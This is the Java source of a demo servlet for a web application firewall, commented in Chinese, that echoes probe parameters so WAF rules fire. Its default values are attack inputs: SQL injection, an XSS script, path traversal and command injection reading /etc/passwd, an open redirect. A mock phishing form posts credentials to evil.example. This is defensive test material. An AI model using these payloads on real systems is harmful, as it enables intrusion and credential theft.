package com.openweb.owc.demos.waf;

import java.io.BufferedReader;
import java.io.IOException;
import java.io.InputStream;
import java.io.PrintWriter;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.List;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

import jakarta.servlet.ServletException;
import jakarta.servlet.http.HttpServlet;
import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletResponse;

/**
 * OWC WAF 交互式演示应用（{@code waf-demo.war} → 上下文 {@code /waf-demo}）。
 *
 * <p>本应用自身**不做任何危险操作**：所有探测端点只把收到的参数（HTML 转义后）回显，用于触发/演示
 * OWC WAF（OWC-DESIGN-009）的检测与阻断；{@code /leak}、{@code /phish} 是安全的模拟响应（假数据）。</p>
 *
 * <ul>
 *   <li>{@code /}：演示首页（状态面板 + 一键探测 + 配置片段/说明）；</li>
 *   <li>{@code /sqli}、{@code /xss}、{@code /traversal}、{@code /rce}、{@code /redirect}：请求侧规则探测；</li>
 *   <li>{@code /login}（GET 表单 / POST 总是失败）：登录撞库/暴力破解演示；</li>
 *   <li>{@code /upload}（GET 表单 / POST multipart，不落盘）：上传木马/webshell 检测演示；</li>
 *   <li>{@code /leak}、{@code /phish}：响应侧 CRS 950130 / 响应钓鱼检测模拟响应；</li>
 *   <li>{@code /benign}、{@code /blocked-path}：正常请求 / 威胁情报 blocklist 路径；</li>
 *   <li>{@code /status}、{@code /events}：JSON —— 当前 WAF 开关/模式（读 state.json / server.json）、
 *       最近 waf.log 事件、本请求的 {@code X-OWC-WAF} 响应头；</li>
 *   <li>{@code /favicon.ico}：204；其余：404。</li>
 * </ul>
 */
public class WafDemoServlet extends HttpServlet {

    private static final long serialVersionUID = 1L;
    private static final String TEMPLATE = "/WEB-INF/waf-home.html";
    private static final String CFG_SNIPPET = "/WEB-INF/waf-demo-config.json";
    private static final String BL_SNIPPET = "/WEB-INF/waf-demo-blocklist.json";
    private static final int MAX_BODY = 512 * 1024;
    private static final Pattern FILENAME = Pattern.compile("filename=\"([^\"]*)\"");

    private volatile String template;
    private volatile String configSnippet;
    private volatile String blocklistSnippet;

    @Override
    public void init() throws ServletException {
        try {
            template = resource(TEMPLATE);
            configSnippet = resource(CFG_SNIPPET);
            blocklistSnippet = resource(BL_SNIPPET);
        } catch (IOException e) {
            throw new ServletException("failed to load waf-demo resources", e);
        }
        if (template == null || template.isEmpty()) {
            template = "<!doctype html><html lang=\"zh-CN\"><head><meta charset=\"utf-8\"><title>OWC WAF 演示</title></head>"
                    + "<body><h1>OWC WAF 演示</h1><p>模板缺失；请访问 <a href=\"{{contextPath}}/\">首页</a>。</p></body></html>";
        }
    }

    private String resource(String path) throws IOException {
        try (InputStream in = getServletContext().getResourceAsStream(path)) {
            return in == null ? "" : new String(in.readAllBytes(), StandardCharsets.UTF_8);
        }
    }

    @Override
    protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
        String p = path(req);
        switch (p) {
            case "/", "/index.html" -> home(req, resp);
            case "/sqli" -> echo(req, resp, "SQL 注入探测（id）", "id", "1' OR '1'='1",
                    "期望命中：CRS 942xxx（SQL 注入）/ OWC 980002（@owcSqli）。WAF 启用后观察响应头 X-OWC-WAF: detected|blocked 与 logs/waf.log。");
            case "/xss" -> echo(req, resp, "XSS 探测（q）", "q", "<script>alert(1)</script>",
                    "期望命中：CRS 941xxx（XSS）/ OWC 980012（@owcXss）。");
            case "/traversal" -> echo(req, resp, "路径穿越 / LFI 探测（file）", "file", "../../../../etc/passwd",
                    "期望命中：CRS 930xxx（LFI/路径遍历）。");
            case "/rce" -> echo(req, resp, "命令注入探测（cmd）", "cmd", ";cat /etc/passwd",
                    "期望命中：CRS 932xxx（RCE/命令注入）。");
            case "/redirect" -> echo(req, resp, "开放重定向探测（next）", "next", "https://evil.example/phish",
                    "期望命中：OWC 980030（开放重定向，redirect|next|... 参数值以 http(s):// 开头）。");
            case "/login" -> loginForm(req, resp);
            case "/upload" -> uploadForm(req, resp);
            case "/leak" -> leak(resp);
            case "/phish" -> phish(resp);
            case "/benign" -> simple(resp, "正常请求", "这是一个正常请求：WAF 启用/阻断模式下也应返回 200（不应误报）。");
            case "/blocked-path" -> simple(resp, "威胁情报 blocklist 路径演示",
                    "当 waf.blocklist.enabled=true 且 blocklist 含 paths: [\"^/waf-demo/blocked-path\"] 时，本路径会被 403 拦截（ruleFamily=THREAT, ruleId 991004）。");
            case "/status" -> status(req, resp);
            case "/events" -> events(resp);
            case "/favicon.ico" -> resp.setStatus(HttpServletResponse.SC_NO_CONTENT);
            default -> notFound(resp, p);
        }
    }

    @Override
    protected void doPost(HttpServletRequest req, HttpServletResponse resp) throws IOException {
        String p = path(req);
        switch (p) {
            case "/login" -> loginPost(req, resp);
            case "/upload" -> uploadPost(req, resp);
            default -> {
                resp.setStatus(HttpServletResponse.SC_METHOD_NOT_ALLOWED);
                resp.setContentType("text/plain;charset=UTF-8");
                resp.getWriter().write("405 — only POST /waf-demo/login and /waf-demo/upload are supported");
            }
        }
    }

    // ------------------------------------------------------------------ 页面

    private void home(HttpServletRequest req, HttpServletResponse resp) throws IOException {
        String[] st = wafSummary();
        String stateText;
        if ("true".equals(st[0])) {
            stateText = "已启用 · mode=" + (st[1] == null ? "?" : st[1]);
        } else if ("false".equals(st[0])) {
            stateText = "已关闭（enabled=false）";
        } else {
            stateText = "未知（waf.enabled 默认 false）";
        }
        String ctx = req.getContextPath() == null ? "" : req.getContextPath();
        String html = template
                .replace("{{contextPath}}", htmlEscape(ctx))
                .replace("{{javaVersion}}", htmlEscape(System.getProperty("java.version", "?")))
                .replace("{{owcHome}}", htmlEscape(System.getProperty("owc.home", "")))
                .replace("{{wafState}}", htmlEscape(stateText))
                .replace("{{wafMode}}", htmlEscape(st[1] == null ? "-" : st[1]))
                .replace("{{wafSource}}", htmlEscape(st[2] == null ? "-" : st[2]))
                .replace("{{wafEvents}}", String.valueOf(countLogLines()))
                .replace("{{configSnippet}}", htmlEscape(configSnippet))
                .replace("{{blocklistSnippet}}", htmlEscape(blocklistSnippet));
        writeHtml(resp, HttpServletResponse.SC_OK, "OWC WAF 演示", html);
    }

    private void echo(HttpServletRequest req, HttpServletResponse resp, String title, String name, String def,
                      String hint) throws IOException {
        String v = param(req, name, def);
        String ctx = req.getContextPath();
        String html = page(title, ctx) + "<div class=\"card\">"
                + "<h2>" + htmlEscape(title) + "</h2>"
                + "<p class=\"muted\">请求参数 <code>" + htmlEscape(name) + "</code> 的值（已 HTML 转义回显；本应用仅回显，不执行任何危险操作）：</p>"
                + "<pre class=\"echo\">" + htmlEscape(v) + "</pre>"
                + "<p class=\"muted\">" + htmlEscape(hint) + "</p>"
                + "<p class=\"muted\">WAF 启用后：<code>X-OWC-WAF: detected</code>（detect 模式，200）或 <code>blocked</code>（block 模式，403）；"
                + "命中事件写入 <code>logs/waf.log</code>（JSONL）。</p>"
                + "<p><a href=\"" + htmlEscape(ctx) + "/\">← 返回 WAF 演示首页</a></p></div>" + footer();
        writeHtml(resp, HttpServletResponse.SC_OK, title, html);
    }

    private void loginForm(HttpServletRequest req, HttpServletResponse resp) throws IOException {
        String ctx = req.getContextPath();
        String html = page("登录撞库演示", ctx) + "<div class=\"card\">"
                + "<h2>登录撞库 / 暴力破解演示</h2>"
                + "<p class=\"muted\">表单 POST 到 <code>/waf-demo/login</code>（本演示总是“登录失败”，仅用于触发登录防护计数）。"
                + "启用 <code>waf.login</code>（paths 含 <code>/waf-demo/login</code>，默认 ip.maxAttempts=5）后，连续 5 次 → 第 6 次起返回 <b>429 + Retry-After</b>。</p>"
                + "<form method=\"post\" action=\"" + htmlEscape(ctx) + "/login\">"
                + "<p><label>账号 <input name=\"account\" value=\"demo\"></label></p>"
                + "<p><label>密码 <input name=\"password\" type=\"password\" value=\"wrong\"></label></p>"
                + "<p><button type=\"submit\">登录（演示：失败）</button></p></form>"
                + "<p class=\"muted\">也可用首页的“模拟撞库（连发 7 次 POST）”按钮观察 429 与 Retry-After。</p>"
                + "<p><a href=\"" + htmlEscape(ctx) + "/\">← 返回 WAF 演示首页</a></p></div>" + footer();
        writeHtml(resp, HttpServletResponse.SC_OK, "登录撞库演示", html);
    }

    private void loginPost(HttpServletRequest req, HttpServletResponse resp) throws IOException {
        String account = param(req, "account", "");
        String ctx = req.getContextPath();
        String html = page("登录失败（演示）", ctx) + "<div class=\"card\">"
                + "<h2>登录失败（演示）</h2>"
                + "<p>账号 <code>" + htmlEscape(account) + "</code> 的本次登录尝试已记录（演示：不校验密码、不创建会话）。</p>"
                + "<p class=\"muted\">若已启用 <code>waf.login</code>：每次 POST 都会计入该 IP / 账号的滑动窗口；达到阈值后 WAF 返回 429（带 <code>Retry-After</code>）或 403，"
                + "事件见 <code>logs/waf.log</code>（ruleFamily=LOGIN，ruleId 990101–990105）。</p>"
                + "<p><a href=\"" + htmlEscape(ctx) + "/\">← 返回 WAF 演示首页</a></p></div>" + footer();
        writeHtml(resp, HttpServletResponse.SC_OK, "登录失败（演示）", html);
    }

    private void uploadForm(HttpServletRequest req, HttpServletResponse resp) throws IOException {
        String ctx = req.getContextPath();
        String html = page("上传木马检测演示", ctx) + "<div class=\"card\">"
                + "<h2>上传 / webshell 检测演示</h2>"
                + "<p class=\"muted\">POST multipart 到 <code>/waf-demo/upload</code>（本演示<b>不落盘</b>，只读取并回显文件名与字节数）。"
                + "启用 <code>waf.upload</code>（paths 含 <code>/waf-demo/upload</code>）后：文件名 <code>.jsp/.php/.jspx…</code>、双扩展名、"
                + "MIME 不符/内嵌脚本、webshell 内容启发式 → block 模式 403（UPLOAD-*，ruleId 990201–990205）。</p>"
                + "<form method=\"post\" action=\"" + htmlEscape(ctx) + "/upload\" enctype=\"multipart/form-data\">"
                + "<p><input type=\"file\" name=\"file\" required> "
                + "<button type=\"submit\">上传（Demo 不落盘）</button></p></form>"
                + "<p class=\"muted\">提示：请选择 <code>.txt</code> 正常文件对照；或使用首页按钮“上传 shell.jsp（内存构造）”/“上传 note.txt”。</p>"
                + "<p><a href=\"" + htmlEscape(ctx) + "/\">← 返回 WAF 演示首页</a></p></div>" + footer();
        writeHtml(resp, HttpServletResponse.SC_OK, "上传木马检测演示", html);
    }

    private void uploadPost(HttpServletRequest req, HttpServletResponse resp) throws IOException {
        byte[] raw = readBody(req.getInputStream(), MAX_BODY);
        String text = new String(raw, StandardCharsets.ISO_8859_1);
        String filename = "";
        Matcher m = FILENAME.matcher(text);
        if (m.find()) {
            filename = m.group(1);
        }
        String ctx = req.getContextPath();
        String html = page("上传已接收（演示，不落盘）", ctx) + "<div class=\"card\">"
                + "<h2>上传已接收（演示，不落盘）</h2>"
                + "<p>文件名：<code>" + htmlEscape(filename.isEmpty() ? "(未识别)" : filename) + "</code>　"
                + "请求体大小：<b>" + raw.length + "</b> 字节</p>"
                + "<p class=\"muted\">本演示不保存文件、不执行任何上传内容。若已启用 <code>waf.upload</code> 且文件名/内容命中规则，"
                + "block 模式下请求会在到达本 Servlet 之前被 WAF 以 403 拦截（UPLOAD-EXT / UPLOAD-NAME / UPLOAD-MIME / UPLOAD-EMBEDDED-SCRIPT / UPLOAD-WEBSHELL）。</p>"
                + "<p><a href=\"" + htmlEscape(ctx) + "/\">← 返回 WAF 演示首页</a></p></div>" + footer();
        writeHtml(resp, HttpServletResponse.SC_OK, "上传已接收（演示）", html);
    }

    private void leak(HttpServletResponse resp) throws IOException {
        resp.setContentType("text/html;charset=UTF-8");
        resp.setCharacterEncoding("UTF-8");
        resp.setStatus(HttpServletResponse.SC_OK);
        resp.getWriter().write("<!doctype html><html><head><title>Index of /secret</title></head><body>"
                + "<h1>Index of /secret</h1>"
                + "<p>（WAF 演示：这是一个模拟“目录列表数据泄露”的响应，仅用于触发响应侧 CRS 950130；不含任何真实敏感数据）</p>"
                + "<ul><li><a href=\"../\">Parent Directory</a></li><li>config.bak</li><li>backup.zip</li></ul>"
                + "</body></html>");
    }

    private void phish(HttpServletResponse resp) throws IOException {
        resp.setContentType("text/html;charset=UTF-8");
        resp.setCharacterEncoding("UTF-8");
        resp.setStatus(HttpServletResponse.SC_OK);
        resp.getWriter().write("<!doctype html><html><head><meta charset=\"utf-8\"><title>模拟被篡改的登录页（响应钓鱼检测演示）</title></head><body>"
                + "<h1>模拟被篡改的登录页</h1>"
                + "<p>（WAF 演示：响应内容含指向外域的 &lt;form action&gt;，用于触发响应钓鱼检测 991201；表单不提交、无实际风险）</p>"
                + "<form method=\"post\" action=\"https://evil.example/steal\">"
                + "<p><input name=\"account\" placeholder=\"账号\"></p>"
                + "<p><input name=\"password\" type=\"password\" placeholder=\"密码\"></p>"
                + "<p><button type=\"submit\">登录</button></p></form></body></html>");
    }

    private void simple(HttpServletResponse resp, String title, String text) throws IOException {
        resp.setContentType("text/plain;charset=UTF-8");
        resp.setCharacterEncoding("UTF-8");
        resp.setStatus(HttpServletResponse.SC_OK);
        resp.getWriter().write(title + " — " + text + "\n");
    }

    private void notFound(HttpServletResponse resp, String p) throws IOException {
        resp.setStatus(HttpServletResponse.SC_NOT_FOUND);
        resp.setContentType("text/html;charset=UTF-8");
        resp.getWriter().write(page("404", "") + "<div class=\"card\"><h2>404 — 页面不存在</h2>"
                + "<p>未找到 <code>" + htmlEscape(p) + "</code>。请访问 <a href=\"/waf-demo/\">/waf-demo/</a>。</p></div>" + footer());
    }

    // ------------------------------------------------------------------ JSON 端点

    private void status(HttpServletRequest req, HttpServletResponse resp) throws IOException {
        String[] st = wafSummary();
        StringBuilder sb = new StringBuilder(512);
        sb.append("{\n  \"app\": \"waf-demo\",\n  \"contextPath\": ").append(json(req.getContextPath())).append(",\n")
                .append("  \"owcHome\": ").append(json(System.getProperty("owc.home", ""))).append(",\n")
                .append("  \"javaVersion\": ").append(json(System.getProperty("java.version", "?"))).append(",\n")
                .append("  \"waf\": {\"enabled\": ").append(st[0] == null ? "null" : st[0])
                .append(", \"mode\": ").append(json(st[1])).append(", \"source\": ").append(json(st[2])).append("},\n")
                .append("  \"events\": {\"count\": ").append(countLogLines()).append("},\n")
                .append("  \"thisRequest\": {\"xOwcWaf\": ").append(json(resp.getHeader("X-OWC-WAF")))
                .append(", \"requestId\": ").append(json(resp.getHeader("X-OWC-Request-Id"))).append("}\n}\n");
        writeJson(resp, sb.toString());
    }

    private void events(HttpServletResponse resp) throws IOException {
        List<String> lines = tailLog(20);
        StringBuilder sb = new StringBuilder();
        sb.append("{\"count\": ").append(countLogLines()).append(", \"showing\": ").append(lines.size())
                .append(", \"lines\": [");
        for (int i = 0; i < lines.size(); i++) {
            if (i > 0) {
                sb.append(", ");
            }
            sb.append(lines.get(i));
        }
        sb.append("]}\n");
        writeJson(resp, sb.toString());
    }

    private void writeJson(HttpServletResponse resp, String json) throws IOException {
        resp.setContentType("application/json;charset=UTF-8");
        resp.setCharacterEncoding("UTF-8");
        resp.setHeader("Cache-Control", "no-store");
        resp.setStatus(HttpServletResponse.SC_OK);
        resp.getWriter().write(json);
    }

    // ------------------------------------------------------------------ WAF 状态/日志读取（只读；演示用）

    /** 返回 {enabled("true"/"false"/null), mode, source}：state.json（运行期覆盖，优先）→ server.json 的 waf 段。 */
    private String[] wafSummary() {
        String home = System.getProperty("owc.home", "");
        if (home.isEmpty()) {
            return new String[] {null, null, "unknown"};
        }
        Path state = Path.of(home, "conf", "waf", "state.json");
        if (Files.isRegularFile(state)) {
            try {
                String t = Files.readString(state, StandardCharsets.UTF_8);
                String en = firstGroup(t, "\"enabled\"\\s*:\\s*(true|false)");
                String md = firstGroup(t, "\"mode\"\\s*:\\s*\"(off|detect|block)\"");
                if (en != null || md != null) {
                    return new String[] {en, md, "state.json"};
                }
            } catch (IOException ignored) {
                // fallthrough
            }
        }
        Path server = Path.of(home, "conf", "server.json");
        if (Files.isRegularFile(server)) {
            try {
                String t = Files.readString(server, StandardCharsets.UTF_8);
                int w = t.indexOf("\"waf\"");
                if (w >= 0) {
                    String sub = t.substring(w, Math.min(t.length(), w + 8000));
                    String en = firstGroup(sub, "\"enabled\"\\s*:\\s*(true|false)");
                    String md = firstGroup(sub, "\"mode\"\\s*:\\s*\"(off|detect|block)\"");
                    return new String[] {en, md, "server.json"};
                }
            } catch (IOException ignored) {
                // fallthrough
            }
        }
        return new String[] {null, null, "unknown"};
    }

    private static String firstGroup(String text, String regex) {
        Matcher m = Pattern.compile(regex).matcher(text);
        return m.find() ? m.group(1) : null;
    }

    private Path wafLog() {
        String home = System.getProperty("owc.home", "");
        return home.isEmpty() ? null : Path.of(home, "logs", "waf.log");
    }

    private int countLogLines() {
        Path log = wafLog();
        if (log == null || !Files.isRegularFile(log)) {
            return 0;
        }
        int n = 0;
        try (BufferedReader r = Files.newBufferedReader(log, StandardCharsets.UTF_8)) {
            while (r.readLine() != null) {
                n++;
            }
        } catch (IOException ignored) {
            return n;
        }
        return n;
    }

    /** waf.log 末 N 条（只保留 JSON 对象行，原样拼入 /events 的 lines 数组）。 */
    private List<String> tailLog(int max) {
        Path log = wafLog();
        List<String> out = new ArrayList<>();
        if (log == null || !Files.isRegularFile(log)) {
            return out;
        }
        try {
            List<String> all = Files.readAllLines(log, StandardCharsets.UTF_8);
            for (int i = Math.max(0, all.size() - max); i < all.size(); i++) {
                String l = all.get(i).trim();
                if (l.startsWith("{") && l.endsWith("}")) {
                    out.add(l);
                }
            }
        } catch (IOException ignored) {
            // ignore
        }
        return out;
    }

    // ------------------------------------------------------------------ 小工具

    private static String path(HttpServletRequest req) {
        String uri = req.getRequestURI() == null ? "/" : req.getRequestURI();
        String ctx = req.getContextPath();
        if (ctx != null && !ctx.isEmpty() && uri.startsWith(ctx)) {
            uri = uri.substring(ctx.length());
        }
        return uri.isEmpty() ? "/" : uri;
    }

    private static String param(HttpServletRequest req, String name, String def) {
        String v = req.getParameter(name);
        return v == null ? def : v;
    }

    private static byte[] readBody(InputStream in, int max) throws IOException {
        java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        int n;
        int total = 0;
        while ((n = in.read(buf)) > 0 && total < max) {
            int take = Math.min(n, max - total);
            bos.write(buf, 0, take);
            total += take;
            if (total >= max) {
                break;
            }
        }
        return bos.toByteArray();
    }

    private static void writeHtml(HttpServletResponse resp, int status, String title, String html) throws IOException {
        resp.setStatus(status);
        resp.setContentType("text/html;charset=UTF-8");
        resp.setCharacterEncoding("UTF-8");
        resp.setHeader("Cache-Control", "no-store");
        resp.getWriter().write(html);
    }

    private static String page(String title, String ctx) {
        return "<!doctype html><html lang=\"zh-CN\"><head><meta charset=\"utf-8\">"
                + "<meta name=\"viewport\" content=\"width=device-width,initial-scale=1\">"
                + "<title>" + htmlEscape(title) + " — OWC WAF 演示</title>"
                + "<style>body{font-family:-apple-system,'PingFang SC','Microsoft YaHei',sans-serif;margin:0;background:#0f172a;color:#e2e8f0;line-height:1.6}"
                + ".wrap{max-width:960px;margin:0 auto;padding:24px}.card{background:#1e293b;border:1px solid #334155;border-radius:10px;padding:20px;margin:16px 0}"
                + "h1{font-size:26px;margin:8px 0}a{color:#7dd3fc}code{background:#0b1220;padding:1px 5px;border-radius:4px;font-size:.92em}"
                + "pre{background:#0b1220;padding:12px;border-radius:8px;overflow:auto;font-size:13px}pre.echo{color:#fde68a}"
                + ".muted{color:#94a3b8;font-size:14px}button{cursor:pointer;background:#2563eb;border:0;color:#fff;padding:7px 12px;border-radius:6px;margin:3px}"
                + "button.alt{background:#475569}input{padding:6px;border-radius:5px;border:1px solid #475569;background:#0b1220;color:#e2e8f0}"
                + "table{border-collapse:collapse;width:100%;font-size:13px}td,th{border:1px solid #334155;padding:5px 7px;text-align:left}"
                + ".ok{color:#86efac}.bad{color:#fca5a5}.muted a{color:#7dd3fc}</style></head><body><div class=\"wrap\">"
                + "<p class=\"muted\"><a href=\"" + htmlEscape(ctx) + "/\">OWC WAF 演示首页</a> · <a href=\"/\">OWC 首页</a></p>";
    }

    private static String footer() {
        return "<p class=\"muted\" style=\"margin:26px 0\">OWC WAF 演示（waf-demo.war）· 设计文档 OWC-DESIGN-009 · "
                + "本应用不执行任何危险操作，仅用于演示 WAF 检测/阻断。</p></div></body></html>";
    }

    /**
     * 集中式 HTML 转义（文本 + 单/双引号属性上下文通用）：{@code & < > " '} → HTML 实体。
     *
     * <p>安全治理（CodeQL {@code java/xss} #25/#26）：本演示会故意回显探测参数（如 {@code /xss?q=...}）以触发
     * WAF 规则，所以「回显」是功能契约的一部分，不能删除；安全性依赖**所有回显都先转义**。原实现名为
     * {@code esc()}，CodeQL 的 Java XSS 查询无法识别自定义转义函数，因此把「经转义的字符串」仍视为污点
     * （告警落在 404 页直写与 {@code writeHtml}）。现统一改名为 {@code htmlEscape}：CodeQL 把名称匹配
     * {@code html_?escape.*} 的方法调用（与 Spring {@code HtmlUtils.htmlEscape} 同类）视为 HTML 转义屏障；
     * 行为上保持 & < > " ' 全转义，文本与带引号属性上下文均安全。今后新增回显必须走本方法。</p>
     */
    private static String htmlEscape(String s) {
        if (s == null) {
            return "";
        }
        StringBuilder sb = new StringBuilder(s.length() + 16);
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            switch (c) {
                case '&' -> sb.append("&amp;");
                case '<' -> sb.append("&lt;");
                case '>' -> sb.append("&gt;");
                case '"' -> sb.append("&quot;");
                case '\'' -> sb.append("&#39;");
                default -> sb.append(c);
            }
        }
        return sb.toString();
    }

    private static String json(String s) {
        if (s == null) {
            return "null";
        }
        StringBuilder sb = new StringBuilder(s.length() + 8).append('"');
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            switch (c) {
                case '"' -> sb.append("\\\"");
                case '\\' -> sb.append("\\\\");
                case '\n' -> sb.append("\\n");
                case '\r' -> sb.append("\\r");
                case '\t' -> sb.append("\\t");
                default -> {
                    if (c < 0x20) {
                        sb.append(String.format("\\u%04x", (int) c));
                    } else {
                        sb.append(c);
                    }
                }
            }
        }
        return sb.append('"').toString();
    }
}
